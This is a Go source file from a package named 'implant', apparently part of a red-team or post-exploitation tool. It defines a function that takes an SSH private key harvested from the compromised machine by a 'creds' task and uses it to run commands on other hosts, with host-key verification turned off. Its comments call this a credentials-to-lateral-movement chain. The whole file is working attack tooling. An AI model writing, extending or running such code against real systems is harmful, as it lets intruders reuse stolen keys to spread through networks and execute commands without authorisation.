package implant

import (
	"fmt"
	"os"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

// sshExec runs a single command on a remote host over SSH using a private
// key discovered on this machine (e.g. by the creds task) - the creds ->
// lateral movement chain.
func sshExec(hostPort, user, keyPath, command string) (string, error) {
	if !strings.Contains(hostPort, ":") {
		hostPort = hostPort + ":22"
	}

	keyBytes, err := readFileLimited(keyPath, 1<<20)
	if err != nil {
		return "", fmt.Errorf("sshexec: read key: %w", err)
	}

	signer, err := ssh.ParsePrivateKey(keyBytes)
	if err != nil {
		return "", fmt.Errorf("sshexec: parse key %s: %w", keyPath, err)
	}

	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.PublicKeys(signer)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), // lab: no known_hosts pinning
		Timeout:         10 * time.Second,
	}

	client, err := ssh.Dial("tcp", hostPort, cfg)
	if err != nil {
		return "", fmt.Errorf("sshexec: dial %s: %w", hostPort, err)
	}
	defer client.Close()

	session, err := client.NewSession()
	if err != nil {
		return "", fmt.Errorf("sshexec: session: %w", err)
	}
	defer session.Close()

	out, err := session.CombinedOutput(command)
	if err != nil {
		if len(out) > 0 {
			return string(out), fmt.Errorf("sshexec: %v (partial output above)", err)
		}
		return "", fmt.Errorf("sshexec: %w", err)
	}
	return fmt.Sprintf("%s@%s$\n%s", user, hostPort, string(out)), nil
}

// readFileLimited reads at most max bytes from path.
func readFileLimited(path string, max int64) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	buf := make([]byte, max)
	n, err := f.Read(buf)
	if err != nil && n == 0 {
		return nil, err
	}
	return buf[:n], nil
}
